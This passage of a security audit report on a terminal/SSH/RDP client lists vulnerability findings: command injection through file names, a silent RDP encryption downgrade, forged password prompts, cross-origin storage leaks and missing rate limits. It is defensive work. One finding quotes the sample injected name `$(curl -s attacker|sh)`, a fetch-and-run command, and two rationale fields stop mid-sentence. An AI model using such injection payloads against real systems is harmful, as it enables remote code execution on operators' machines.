#### X-00fbe152ca Upstream SOCKS5 negotiation for the first SSH hop has no deadline or cancel-close in this repository, so a hostile proxy stalls WebProxyStart indefinitely

- **等级**：低（`low`） · **置信**：low · **类别**：`uncontrolled-resource-consumption` · **来源步骤**：dependency parsers
- **位置**：`backend/session/tunnel_forward.go:537`
- **二次核查**：已确认 · 证据 app_webproxy.go:65-66 ; backend/session/tunnel_forward.go:533-539 (no deadline; compare :568 and :706)
- **成立条件（conditional）**：golang.org/x/net v0.64.0 proxy.SOCKS5 leaves the SOCKS5 negotiation read unbounded when the context carries no deadline (see resolution C-2).
- **攻击者**：The upstream SOCKS5 proxy endpoint of a saved or system proxy (remote party P1, or an on-path LAN attacker who answers the proxy host:port), when malicious, compromised or simply stalled.
- **到达路径**：renderer calls WebProxyStart (app_webproxy.go:42) -> resolveWebUpstreamProxy builds SocksProxy (app_webproxy.go:84) -> ExitDialer with context.WithCancel(context.Background()), no deadline (app_webproxy.go:65-66) -> dialChain (backend/session/tunnel_forward.go:432) -> dialFirstHopContext (backend/session/tunnel_forward.go:456) -> proxy.SOCKS5 + DialContext (backend/session/tunnel_forward.go:533,537) -> the dependency's socks dialer waits for the method-selection reply on a connection nobody bounds -> WebProxyStart never returns and the attempt goroutine plus socket stay alive; each further attempt adds another
- **缺失的控制**：A deadline, or a cancel-close, on the connection that carries the SOCKS5 negotiation. The repository sets one on every sibling step (backend/session/tunnel_forward.go:491 for the SSH handshake, :568 for the HTTP CONNECT reply, :706 for its own server-side SOCKS5 handshake) and gives the tunnel-start path a 30 s attempt deadline (backend/session/tunnel_forward.go:124), but the ExitDialer path passes a cancel-only context (app_webproxy.go:65) and nothing closes the proxy conn before the dial returns.
- **影响**：A stalled or hostile proxy leaves the embedded-browser start call unresolved and leaks one goroutine and one socket per call in the single backend process (asset A8); the operator gets a web tab that never starts and cannot cancel it.
- **前置条件**：The operator configured the embedded-browser connection with an SSH egress chain whose first hop dials through a SOCKS5 upstream proxy, opens that tab, and the proxy accepts TCP but never answers the method-selection request.
- **影响面**：own
- **修复方向**：Smallest change: give the outbound proxy dial its own bound instead of relying on the context - in app_webproxy.go:65 create a setup context with context.WithTimeout (e.g. 30 s, as backend/session/tunnel_forward.go:124 does), or pass proxy.SOCKS5 a forward Dialer whose DialContext returns the conn wrapped so that an absolute deadline is set, and clear it only after the first write succeeds. Keep the existing cancel-only context for the dialer's lifetime.
- **核查理由**：The path is real in this repository: app_webproxy.go:65 passes a cancel-only context, dialChain (tunnel_forward.go:433-491) sets a deadline only on the SSH handshake, and dialFirstHopContext hands a 30 s net.Dialer (which bounds the connect, not the greeting) to proxy.SOCKS5 and never closes the socket while the dial is outstanding — unlike the HTTP-CONNECT and server-side SOCKS5 steps at :568 and :706. The deciding fact is outside the repository: holding it as a conditional finding assumes golang.org/x/net's SOCKS5 dialer applies no deadline of its own when the context carries none; the gain
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-3fc1bf9c06"></a>
#### F-3fc1bf9c06 Tunnel accept loop and pipe bound neither concurrent connections nor connection lifetime

- **等级**：低（`low`） · **置信**：high · **类别**：`resource-exhaustion` · **来源步骤**：unit review
- **位置**：`backend/session/tunnel_forward.go:602`
- **二次核查**：已确认 · 证据 backend/session/tunnel_forward.go:602-608 (acceptLoop), :614-621 (pipe), :713 (deadline cleared)
- **攻击者**：P5 (LAN peer of an exposed local/dynamic/remote tunnel) or P6 (local process reaching a loopback tunnel); it controls how many connections it opens and how long it keeps them idle.
- **到达路径**：acceptLoop tunnel_forward.go:602-610 spawns go handle(conn) for every accepted connection with no semaphore -> for dynamic mode socks5Negotiate tunnel_forward.go:705 clears the deadline on success (tunnel_forward.go:713) -> pipe tunnel_forward.go:614-621 keeps two io.Copy goroutines and their 32 KB buffers alive until one side closes; nothing sets an idle or absolute deadline on the forwarded legs.
- **缺失的控制**：No cap on concurrent forwarded connections and no idle/absolute timeout after the handshake; the sibling loopback proxy bounds itself to one client at a time (wsPairRegistry.claim, vnc_proxy.go:39-48) and Stop waits for every pair.
- **影响**：A single peer can pin an unbounded number of goroutines and copy buffers in the single local backend process, degrading or exhausting process availability (asset A8) for the operator's live sessions.
- **前置条件**：The operator started a local, dynamic or remote tunnel and the peer can reach the listener.
- **影响面**：own
- **修复方向**：Cap concurrent pairs per tunnel in acceptLoop (reject or close beyond a fixed number) and set an idle deadline on each forwarded leg, refreshed on traffic.
- **核查理由**：acceptLoop spawns a goroutine per accepted connection with no semaphore, pipe holds both copy directions until one side closes, and socks5Negotiate clears the only deadline on success, so an idle forwarded connection is never reaped.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-b13ea548b8"></a>
#### F-b13ea548b8 No limit on failed SOCKS5 username/password attempts on an exposed dynamic tunnel

- **等级**：低（`low`） · **置信**：high · **类别**：`missing-rate-limit` · **来源步骤**：unit review
- **位置**：`backend/session/tunnel_forward.go:834`
- **二次核查**：已确认 · 证据 backend/session/tunnel_forward.go:834 (socks5Authenticate) with the uncapped acceptLoop at :602
- **攻击者**：P5, a LAN peer that can reach the tunnel's non-loopback SOCKS5 listener; it controls the RFC 1929 username and password fields.
- **到达路径**：net.Listen on the operator-chosen exposed address tunnel_forward.go:289 -> acceptLoop tunnel_forward.go:602 (one goroutine per connection, no cap) -> socks5Negotiate tunnel_forward.go:705 (10 s deadline per connection only) -> socks5Authenticate tunnel_forward.go:811 -> comparison at tunnel_forward.go:834, which returns an error but records nothing and never closes the listener or throttles the peer.
- **缺失的控制**：There is no attempt counter, lockout, or per-peer rate limit anywhere in tunnel_forward.go; the only bound is the 10 s per-connection handshake deadline, and connections are unlimited, so guesses can be issued in parallel. The MCP listener in the same tree bounds prompts per client (approvalRateMax, threat model S7 I6).
- **影响**：A weak SOCKS password on an exposed dynamic tunnel can be guessed offline-speed by any LAN host, after which the attacker gains the full open-proxy capability described above (assets A3/A5).
- **前置条件**：The operator created a dynamic tunnel on a non-loopback address with SOCKS credentials, and the password is guessable.
- **影响面**：own
- **修复方向**：Count failed socks5Authenticate results per source address (and globally) in a sliding window and refuse further connections from that source, or the whole listener, for a back-off period after a small number of failures.
- **核查理由**：The comparison at tunnel_forward.go:834 records nothing, closes nothing and applies no delay, and no attempt counter, lockout or per-peer limit exists anywhere on this path, so the only cost to the attacker is the 10 s per-connection handshake deadline.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

<a id="f-788caa935a"></a>
#### F-788caa935a WebDAV recursive download follows the server's directory tree with no depth or cycle bound

- **等级**：低（`low`） · **置信**：medium · **类别**：`uncontrolled-recursion` · **来源步骤**：unit review
- **位置**：`backend/session/webdav_session.go:580`
- **二次核查**：已确认 · 证据 backend/session/webdav_session.go:580
- **攻击者**：P1, a malicious or compromised WebDAV server; it controls every PROPFIND listing returned during a folder download.
- **到达路径**：operator downloads a remote folder -> backend/session/webdav_session.go:425 s.downloadDir -> :605 client.ReadDir(remoteDir) -> :620-637 loop over the server-supplied entries, recursing at :630 for each directory -> :598 s.calcWebdavRemoteDirSize, which recurses at :580 for each listed directory; a server that answers every path with a listing that still contains a subdirectory (inferred step, fully inside P1's control per the threat model) keeps both walks going with no terminating condition
- **缺失的控制**：No maximum depth, no maximum entry count and no visited-path set on the recursive walk; only the literal names "." and ".." are skipped (:576, :621), and the sizing walk at :568-590 never consults task.ctx, so cancelling the transfer does not stop it.
- **影响**：A8 and A2: unbounded goroutine stack and memory growth plus an endless stream of writes into the destination directory, ending in a backend crash or a filled disk on the operator's machine from one folder download.
- **前置条件**：The operator must start a folder download against the hostile server, and the server must answer an impractically long directory chain (one round trip per level).
- **影响面**：own
- **修复方向**：Carry a depth counter (and a visited set of resolved remote paths) through calcWebdavRemoteDirSize and downloadDir, refuse to descend past a fixed depth or into an already-visited path, and check task.ctx in the sizing walk.
- **核查理由**：No bound exists at webdav_session.go:580 or :630 and the size walk takes no context, so the missing limits are real; the fatal outcome needs millions of round trips, so the practical gain is a non-cancellable, slowly growing walk rather than a one-request crash.
- **修复后验证**：`go test ./backend/session/...`；并确认 §0.2 对应加固未被削弱。

### 模块：frontend/components（27 条）

<a id="f-5c96265669"></a>
#### F-5c96265669 Silent automatic downgrade to unencrypted Standard RDP Security after a server-controlled negotiation failure

- **等级**：高（`high`） · **置信**：medium · **类别**：`security-downgrade` · **来源步骤**：unit review
- **位置**：`frontend/src/components/RDPTabContent.vue:769`
- **二次核查**：已确认 · 证据 frontend/src/components/RDPTabContent.vue:769-777, backend/session/desktop_probe.go:88-92, backend/session/rdp_session.go:720-728 (pin only on the TLS leg)
- **攻击者**：P1, the RDP server (or an on-path attacker between the client and the server), on a connection using the default `nla-prefer` security mode. It controls the X.224 negotiation-failure text and the TLS alerts that the engine reports as the connect/run failure reason.
- **到达路径**：RDP server answers the pre-TLS X.224 negotiation with NEG_FAILURE code=2 'server only supports Standard RDP Security' -> engine text arrives as the connect/run reason (frontend/src/components/RDPTabContent.vue:653 and :640, `describeError`) -> `retryWithSecurityFallback` matches `/STANDARD_RDP_SECURITY|Standard RDP Security/i` (RDPTabContent.vue:769) -> `activeSecurityMode = 'unencrypted'` (RDPTabContent.vue:771), and because `activeSecurityMode` is only re-resolved on an explicit retry (RDPTabContent.vue:784, reset guarded at :433) the downgrade persists for every later reconnect -> `reconnect()` reconnects with `rdpSecurityMode: 'unencrypted'` (RDPTabContent.vue:1395, :709) -> `rdpNegProtocols` then offers only `x224ProtoRDP` (backend/session/desktop_probe.go:90-91), so no TLS is negotiated and no certificate exists -> the TOFU certificate pin at backend/session/rdp_session.go:725 is never evaluated, and the encryption level is chosen by the server (backend/session/session.go:131-135: 'the encryption level (RC4 40/56/128-bit or none) is dictated by the server, so it is plaintext against servers that choose none').
- **缺失的控制**：No operator confirmation (and no per-connection opt-in) before switching to the unencrypted/Standard-RDP-Security mode: the fallback is applied silently, no dialog is shown, and the status bar never displays the active security mode, so the downgrade is invisible to the operator.
- **影响**：An on-path attacker who impersonates the RDP server obtains the operator's RDP credentials and the entire remote desktop stream in cleartext or under server-chosen RC4-40, and no host identity check runs at all because unencrypted mode carries no server certificate.
- **前置条件**：On-path position or a hostile server; the connection in `nla-prefer` (the default for every saved connection without an explicit mode); the downgrade must go unnoticed.
- **影响面**：other-users
- **修复方向**：Do not downgrade to 'unencrypted' automatically: surface the negotiation failure and keep the configured mode (as 'nla'/'tls' already do), or require an explicit operator confirmation — and show the resulting mode in the status bar — before reconnecting with Standard RDP Security.
- **核查理由**：retryWithSecurityFallback switches to `unencrypted` on a peer-supplied string with no dialog, clears the error message and only writes an RDP log line, and the mode then persists for later reconnects (activeSecurityMode is only re-resolved when clientGeneration is 0). This is not the documented contract of the mode: session.go:127-131 and types/session.ts:72-76 describe `nla-prefer` as NLA falling back to TLS only, and the user-facing hint (rdpErrorHint.ts:10, en.json:1007) tells the operator to select the legacy mode by hand — so the code's own comment at RDPTabContent.vue:749-756 is the only
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-979ac79a5f"></a>
#### F-979ac79a5f OS file-drop path is written into the local shell stream unquoted and without the multi-line paste confirmation

- **等级**：中（`medium`） · **置信**：medium · **类别**：`os-command-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/BaseTerminal.vue:771`
- **二次核查**：已确认 · 证据 frontend/src/components/BaseTerminal.vue:771
- **攻击者**：P4/P1: a party that chooses a file name (a hostile SFTP/FTP/WebDAV/S3 or archive entry the operator downloads), controlling the characters of the local path the operator later drags onto a local terminal panel.
- **到达路径**：file name chosen by the remote endpoint -> saved verbatim under the download directory (inferred step, `backend/session/sftp_session.go:1691` uses filepath.Base of the remote name) -> operator drags it onto a local-mode terminal -> `common:WindowFilesDropped` (frontend/src/composables/useFilePanel.ts:1149) -> `onNativePathsDropped` (BaseTerminal.vue:763) -> `toShellPath` only wraps the path in double quotes when it contains a space and performs no escaping of quotes, `$`, backticks, `;`, `|`, `&` or newlines (BaseTerminal.vue:759) -> `queuedSessionWrite(props.sessionId, text)` writes the raw path text into the PTY (BaseTerminal.vue:771).
- **缺失的控制**：No shell quoting/escaping of the dropped path for the target shell (`toShellPath` quotes only on a space, so `$(...)`, `"`, `;`, `|` and CR/LF survive), and no call to `confirmMultilinePaste`, which the sibling clipboard path applies to the same PTY at BaseTerminal.vue:2829. A path containing a line break is therefore executed as several shell lines with no dialog and no keypress.
- **影响**：Command execution as the operator's own user on the local machine (A2 local filesystem, A5 control plane) from a file name the operator never read: on Enter the shell expands the injected substitution/metacharacters, and an embedded newline runs the first line immediately. Bypasses the multi-line-paste guard the project added for exactly this class (issue #1370).
- **前置条件**：The operator must download a file whose server-chosen name carries shell metacharacters or a newline and drag it onto a local-mode terminal; the newline variant is POSIX-only because Windows forbids control characters in names.
- **影响面**：own
- **修复方向**：Quote the path for the resolved shell (POSIX single-quote with `'`-escaping, PowerShell single-quote doubling, cmd `^`-escaping) instead of quoting on spaces only, and pass the joined text through `confirmMultilinePaste` before `queuedSessionWrite` whenever it contains a line break.
- **核查理由**：toShellPath (BaseTerminal.vue:759) quotes only on a space and escapes nothing, onNativePathsDropped writes the joined text to the PTY unchanged (:771), and the sibling paste path for the same terminal calls confirmMultilinePaste, so the missing quoting and the missing confirmation are both real and only the operator's own shell stands behind them.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-503a02cd66"></a>
#### X-503a02cd66 Password-offer trust is decided from terminal screen text the remote host can forge

- **等级**：中（`medium`） · **置信**：medium · **类别**：`anti-phishing-control-bypass` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/components/BaseTerminal.vue:1815`
- **二次核查**：已确认 · 证据 frontend/src/components/BaseTerminal.vue:1798-1826 (record at :1815) with frontend/src/services/passwordPrompt.ts:134-137,161-186 and the shortcut gate at frontend/src/composables/usePasswordPromptOff
- **攻击者**：A hostile or compromised SSH/telnet endpoint (P1) that controls the bytes it prints into the cursor row, and prints a fake password prompt.
- **到达路径**：remote output writes characters without a newline into the cursor row -> the operator presses Enter and `fromScreen.length >= line.length ? fromScreen : line` records the host-written row as lastCommand (frontend/src/components/BaseTerminal.vue:1795-1815) -> passwordOffer.recordCommand feeds assessPasswordOffer, whose trigger and trust come from that line (frontend/src/services/passwordPrompt.ts:160-235) -> a fabricated prompt graded 'expected' (allowShortcut true, no unrequested-prompt warning) so Alt+Enter auto-fills the connection or a ranked saved credential.
- **缺失的控制**：The "did the operator ask for this" evidence is taken from remote-echoed screen text instead of the operator's typed line, so the suspect downgrade that protects against unrequested prompts can be forged.
- **影响**：A key-authenticated host that never learned the stored sudo password (or the saved identity password of another host) gets it sent by a single operator shortcut at a prompt the host invented, with the warning banner suppressed.
- **前置条件**：The operator presses Enter on a line shorter than the row text the host wrote (or the host rewrites the row first), and then presses Alt+Enter at the following fake prompt; saved password must exist and the feature is enabled.
- **影响面**：other-users
- **修复方向**：Record lastCommand from terminalInput's typed line buffer only, or accept the screen row only when it starts with the typed line; treat any mismatch as unrequested.
- **核查理由**：lastCommand is taken from the remote-echoed screen row whenever it is at least as long as the typed line, and assessPasswordOffer derives both the trigger kind and the trust from that string; a host that prints e.g. 'sudo ...' on the cursor row and then '[sudo] password for <user>:' therefore gets trust 'expected', allowShortcut true and no reasonUnrequested banner.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-0c4d484448"></a>
#### F-0c4d484448 Popup handoff ships the proxied page's localStorage/sessionStorage to any cross-origin target the page names

- **等级**：中（`medium`） · **置信**：high · **类别**：`cross-origin-data-disclosure` · **来源步骤**：unit review
- **位置**：`frontend/src/components/BrowserTabContent.vue:314`
- **二次核查**：已确认 · 证据 frontend/src/components/BrowserTabContent.vue:314-327
- **攻击者**：The remote page rendered in the embedded browser iframe (threat model P1) and any link it shows or origin it names — the page decides the popup target origin via an `http(s)` link or `window.open()`.
- **到达路径**：Page script calls the overridden `window.open()`/a `target=_blank` link (`backend/webproxy/webproxy.go:768`, hook at `webproxy.go:784`) -> injected script posts `{source:'uniterm-webproxy', type:'open', href}` to the app (`webproxy.go:766`, `webproxy.go:767`) -> `onFrameMessage` accepts it after checking only the source window (`BrowserTabContent.vue:185-206`) -> `openProxiedTab` builds a panel config with the page-supplied URL (`BrowserTabContent.vue:261-308`) -> a cross-origin target sets off `requestStorageSnapshot()`, which asks the current page for its whole localStorage/sessionStorage (`BrowserTabContent.vue:230-251, 314`) -> the snapshot is stored on the new panel as `webStorageHandoff` (`BrowserTabContent.vue:327`) -> `startProxy`/`launch` pass it to `WebProxyStart` (`BrowserTabContent.vue:402, 464-475`) -> the backend writes it into the FIRST HTML response of that arbitrary origin (`backend/webproxy/webproxy.go:824-826`), so the target origin's own scripts read the source origin's session keys as their own localStorage/sessionStorage.
- **缺失的控制**：No check that the popup target origin is the source page's own origin, the same site, or an origin the operator approved, before the source origin's full Web Storage is handed to it; the only branch that skips the handoff is exact same-loopback-origin (`BrowserTabContent.vue:290-299`), so every other origin — including any third-party site the page links to — receives the snapshot.
- **影响**：The operator's session state for the proxied host (the code itself names appliance keys such as `sid`/`garc`) is written into an unrelated origin's document, which that origin's scripts read and can forward; a page that gets the operator to click one external link, or that can call `window.open()`, discloses the appliance/database console session to a third party. The same primitive lets a hostile page plant attacker-chosen keys and values in the Web Storage of any origin it names before that origin's scripts run.
- **前置条件**：A web tab is open; the page calls window.open() or a target=_blank link with a non-loopback absolute URL (automatic for a hostile page), or the operator follows such a link, and the new tab is loaded.
- **影响面**：own
- **修复方向**：Only pass the handoff when the target origin is related to the source (same registrable host, or an explicit operator confirmation naming the target host); otherwise start the popup proxy with no `storageLocal`/`storageSession`.
- **核查理由**：The only branch that skips the handoff is an exact match against the tab's own loopback origin (BrowserTabContent.vue:290-299); any other target gets `requestStorageSnapshot()` (314), the panel stores it as `webStorageHandoff` (327), and WebProxyStart passes it to the backend, which writes the payload into the first HTML response of that origin (webproxy.go:824-826) with no same-origin, same-site or allowlist check on the popup target.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-0d2bb3f526"></a>
#### X-0d2bb3f526 Stored web-connection host is handed to the OS URI handler with no scheme allow-list, unlike the in-app launcher

- **等级**：中（`medium`） · **置信**：medium · **类别**：`handler-scheme-injection` · **来源步骤**：entry-point pass
- **位置**：`frontend/src/components/ConnectionContextMenu.vue:210`
- **二次核查**：已确认 · 证据 frontend/src/components/ConnectionContextMenu.vue:205-213 (:210); contrast frontend/src/utils/externalLinks.ts:32-34 and backend/webproxy/webproxy.go:909-924; import keeps host at backend/importer/san
- **成立条件（conditional）**：The OS handler that Browser.OpenURL invokes acts on a `file://` or registered-protocol URI (launching a file or a handler) instead of refusing it or opening it inertly.
- **攻击者**：the author of a connection export file (.utm) that the operator imports (P4); the value they control is a connection record's `type` ("web") and `host` (the URL field)
- **到达路径**：attacker-authored .utm -> frontend/src/components/ImportDialog.vue:127 ParseImportFile -> app.go:1865 (parse) -> app.go:1893 importer.SanitizeImported keeps `host` and `type` (backend/importer/sanitize.go:10 clears only post-login script/steps and the X11 command) -> app.go:1894 MergeImported stores the record -> operator right-clicks the saved web connection, frontend/src/components/ConnectionContextMenu.vue:22 -> :207 `props.config?.host` -> :210 `Browser.OpenURL(raw.includes('://') ? raw : 'https://'+raw)` with the attacker's scheme -> OS URI/protocol handler (inferred step: the Wails Browser.OpenURL shim invokes xdg-open / `open` / ShellExecute with the URI unexamined)
- **缺失的控制**：A scheme allow-list before the external handoff. The sibling readers of the same stored field have it: frontend/src/utils/externalLinks.ts:32 admits only http/https/mailto and drops everything else (with a test asserting `javascript:` is dropped), and the in-app launcher backend/webproxy/webproxy.go:921 `normalizeTarget` refuses any scheme other than http/https. Replacing `://`-detection with a protocol prefix at :210 keeps `file://`, `ms-msdt:`, vendor protocol handlers and any other registered scheme intact.
- **影响**：A connection record that the operator only imported (never opened) can name an arbitrary URI, and one context-menu click launches it through the OS handler: opening a local executable or a remote `file://` share (a .lnk on an attacker SMB share), or invoking an installed protocol handler that performs the action. Gain is code/handler execution in the operator's own session (A2/A5), reached by a file the threat model classes as untrusted (P4) rather than by an action of the operator's own typing.
- **前置条件**：The operator imports the .utm and then picks the 'open in system browser' item for that web connection.
- **影响面**：own
- **修复方向**：At frontend/src/components/ConnectionContextMenu.vue:210, parse the stored value and call Browser.OpenURL only when the protocol is http: or https: (reuse `decideLinkAction` from frontend/src/utils/externalLinks.ts); additionally clear or reject a non-http(s) `host` on a `type == "web"` record in backend/importer/sanitize.go SanitizeImported so the bad value never reaches the store.
- **核查理由**：onOpenInSystemBrowser passes the stored host to Browser.OpenURL after only a 'contains ://' test, while the two sibling consumers of the same field restrict the scheme to http/https, and SanitizeImported leaves host and type untouched on import.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-e2a213fe1d"></a>
#### F-e2a213fe1d Embedded-browser ("web") connections disable upstream TLS certificate verification by default

- **等级**：中（`medium`） · **置信**：high · **类别**：`insecure-tls-default` · **来源步骤**：unit review
- **位置**：`frontend/src/components/ConnectionForm.vue:1435`
- **二次核查**：已确认 · 证据 frontend/src/components/ConnectionForm.vue:1435
- **攻击者**：An on-path attacker between the operator's machine and the configured web appliance (or a hostile resolver/route to it) — P1 remote endpoint, controlling the TLS handshake of the target.
- **到达路径**：new "web" connection gets form.webInsecureTls = true (ConnectionForm.vue:1435, justified only by the comment at 1433-1435) -> re-imposed unconditionally when the type switches to 'web' (ConnectionForm.vue:1803-1805) -> normalizeForm keeps it for the web type (ConnectionForm.vue:2258-2260) and it is emitted on save/connect (ConnectionForm.vue:2386-2422) -> BrowserTabContent.vue:406 passes !!config.webInsecureTls to WebProxyStart -> app_webproxy.go:30 -> backend/webproxy/webproxy.go:234 tls.Config{InsecureSkipVerify: opts.InsecureTLS} on every upstream request of the tab.
- **缺失的控制**：A verified-by-default TLS posture: the opt-out is preset to "skip" for every web connection instead of requiring a per-connection operator decision, and a type switch silently re-enables it after the operator has turned it off.
- **影响**：An attacker in the path of the appliance connection presents any certificate, impersonates the appliance and reads or alters everything the operator does in the tab — web-console logins, BMC/KVM session and cookies — with no certificate error and no explicit notice in the app.
- **前置条件**：The operator saves or switches to a web connection without noticing the pre-checked switch, and the attacker has network position on the path to the appliance.
- **影响面**：own
- **修复方向**：Set webInsecureTls: false in the form defaults (line 1435) and remove the force-enable at lines 1803-1805; keep the per-connection switch and its hint so an appliance with a self-signed certificate is still reachable when the operator opts in.
- **核查理由**：`webInsecureTls: true` is the form default (1435) and is re-imposed unconditionally when the type becomes 'web' (1803-1805), it survives normalizeForm for the web type (2258-2260) and is passed to `WebProxyStart` (BrowserTabContent.vue:406) into `tls.Config{InsecureSkipVerify: opts.InsecureTLS}` (webproxy.go:234); the written reason only explains why self-signed appliances exist and does not require any operator decision, so the secure-default control is genuinely absent.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="x-9d3889936a"></a>
#### X-9d3889936a File editor dialog is not bound to the session that opened it

- **等级**：中（`medium`） · **置信**：medium · **类别**：`cross-session-state-confusion` · **来源步骤**：cross-unit pass
- **位置**：`frontend/src/components/FileEditorDialog.vue:460`
- **二次核查**：已确认 · 证据 frontend/src/components/FileEditorDialog.vue:390,454-466; frontend/src/components/FileSidebar.vue:165-170,250
- **攻击者**：A hostile SFTP/SSH endpoint (P1) that serves the file the operator opens, combined with an active files-panel switch while the dialog is open.
- **到达路径**：the singleton companion sidebar renders FileEditorDialog with the live active-session id (frontend/src/components/FileSidebar.vue:165-168) -> the dialog keeps editorPath and buffer because it watches only props.visible (frontend/src/components/FileEditorDialog.vue:390) -> the operator saves and onSave writes editorContent to props.sessionId at editorPath (:459-466), so the bytes served by host A land at the same path on host B.
- **缺失的控制**：No closing or fencing when props.sessionId changes: the dialog does not compare the saving session with the session that opened the file, and the parent keeps the instance alive across panel switches.
- **影响**：Content chosen by one remote host overwrites a same-named file on another host the operator is connected to (for example ~/.bashrc or an sshd config), i.e. a cross-principal write performed with the operator's authority.
- **前置条件**：A hostile/compromised SFTP host serves the file; the operator opens it in the editor dialog, presses an unguarded tab/panel switch shortcut (Ctrl+PageDown/Ctrl+Tab, App.vue:969-1037 has no dialog guard) while the dialog is open, and then saves.
- **影响面**：other-users
- **修复方向**：Watch props.sessionId (and the panel id) in the dialog and close or abort on change, or capture the opening session id in open() and refuse to save when props.sessionId differs.
- **核查理由**：The dialog stores editorPath/buffer at open and never fences on props.sessionId (only `watch(() => props.visible)`, FileEditorDialog.vue:390), while FileSidebar passes the live companion session id (FileSidebar.vue:168, 250) and onSave writes to `props.sessionId` at the old path (FileEditorDialog.vue:454-459).
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-d73170874c"></a>
#### F-d73170874c Remote-supplied file name typed unescaped into a live PTY by "Copy path to terminal"

- **等级**：中（`medium`） · **置信**：high · **类别**：`command-injection` · **来源步骤**：unit review
- **位置**：`frontend/src/components/FileSidebar.vue:528`
- **二次核查**：已确认 · 证据 frontend/src/components/FileSidebar.vue:523-528
- **攻击者**：Anyone who can create a file name in a directory the operator browses over SFTP (a hostile or compromised remote endpoint, or another unprivileged user of a shared remote host such as /tmp), and any page that can drive the terminal's cwd.
- **到达路径**：remote directory listing entry name -> FileList.vue:856 `buildSelectedPathsText` joins `joinPath(breadcrumbPath, i.name)` with no quoting or control-character stripping -> FileList.vue:878 `emit('copyPathToTerminal', text)` -> FileSidebar.vue:523 `onCopyPathToTerminal(text)` -> FileSidebar.vue:528 `queuedSessionWrite(sid, text)` -> services/sessionWriter.ts:23 writes the raw string to `SessionWrite` for the owning terminal session, which is the operator's shell on that host.
- **缺失的控制**：No escaping or rejection of shell metacharacters, newlines and other control characters before a remote-controlled name is written to the PTY; `joinPath` (composables/useFilePanel.ts:61) only concatenates, and the comment at FileList.vue:876 assumes the text is inert because it has no trailing newline, which is false for a name containing `\n`, `;`, `$(...)` or backticks.
- **影响**：Command execution as the operator's remote account on that host: a name such as `$(curl -s attacker|sh)` (or a name containing a newline) is evaluated by the shell the moment the operator uses the "Copy path to terminal" menu entry on that entry. That account is the operator's, not the attacker's, so it exposes whatever that session can reach (agent forwarding, saved keys, A1/A3 infrastructure).
- **前置条件**：The operator right-clicks the crafted entry and chooses 'Copy path to terminal' while a terminal panel owns the sidebar's session; a name with an embedded newline is needed for execution without the operator pressing Enter.
- **影响面**：own
- **修复方向**：Reject or escape the value before it reaches the PTY: refuse names containing control characters (`\n`, `\r`, NUL) and single-quote the path (or emit it as a bracketed paste / quoted argument) in `onCopyPathToTerminal` so the shell treats it as data, not as command syntax.
- **核查理由**：`buildSelectedPathsText` joins `joinPath(base, i.name)` with no quoting or control-character rejection (FileList.vue:856-861), emits it raw (878) and `onCopyPathToTerminal` passes it to `queuedSessionWrite` for the session PTY (FileSidebar.vue:523-528), whose only comment relies on the absence of a trailing newline — which an embedded newline in a remote name defeats.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-7619024f71"></a>
#### F-7619024f71 A late-resolving SFTP listing is cached and displayed under the newly active connection

- **等级**：中（`medium`） · **置信**：medium · **类别**：`cross-connection-state-confusion` · **来源步骤**：unit review
- **位置**：`frontend/src/components/FileSidebar.vue:703`
- **二次核查**：已确认 · 证据 frontend/src/components/FileSidebar.vue:679
- **攻击者**：A hostile or compromised SFTP endpoint (P1) that controls how long its directory listing takes to answer, combined with the operator switching between two connection panels.
- **到达路径**：hostile server delays `SftpListRemote` -> FileSidebar.vue:679 `watch(sessionId)` switches panels but never invalidates the in-flight load (it only clears `files`/`cwd` or restores the new panel's cache; the per-listing `version` guard in composables/useFilePanel.ts:997 is only bumped by `onCancelLoad`/a newer `loadDir`) -> the old session's result is applied to the shared `files`/`cwd` refs -> FileSidebar.vue:703 `watch([files, cwd])` stores that listing under `companionStore.activeFilesPanelId`, i.e. the other connection -> the pane shows, and every operation (`onDelete`/`onRename`/`onChmod`/`onDownloadTo` -> `joinPath(cwd.value, item.name)`) then builds a path from the hostile server's cwd and names against the other connection's session.
- **缺失的控制**：The listing result and the view cache are not bound to the connection/session that produced them: the panel-switch watch does not cancel or version-fence the pending load, and the cache write at line 706 keys on the currently active panel instead of the session that produced the data.
- **影响**：A hostile server A chooses the directory and file names the operator sees while connection B is active, so an operator action (`delete`, `rename`, `chmod`, `download to`) on B is performed on paths A selected — arbitrary file modification on another principal's host under the operator's authority — and A's listing is persisted into B's view cache and shown again on the next switch back.
- **前置条件**：A listing for panel A is in flight when the operator switches to panel B, B already has a cached non-empty listing (so restoreCache returns before any refresh bumps the version counter), and the operator then deletes, renames or chmods the stale entry.
- **影响面**：own
- **修复方向**：Capture the panel id and session id at the start of each load in FileSidebar and drop the result when either changed (bump the listing `version` in the `sessionId` watch), and write the cache only when the completing session still matches `companionStore.currentSftpSessionId`.
- **核查理由**：The sessionId watcher at :679 neither cancels nor version-bumps the pending loadDir, and the [files,cwd] watcher at :703 keys the cache write on the currently active panel, so A's late result lands in B's view and B's operations; only the per-instance version counter in useFilePanel.ts:990-997 would drop it, and a panel switch never touches it.
- **修复后验证**：`cd frontend && npx vitest run <相关测试文件> && npm run typecheck`；并确认 §0.2 对应加固未被削弱。

<a id="f-a6c26db363"></a>
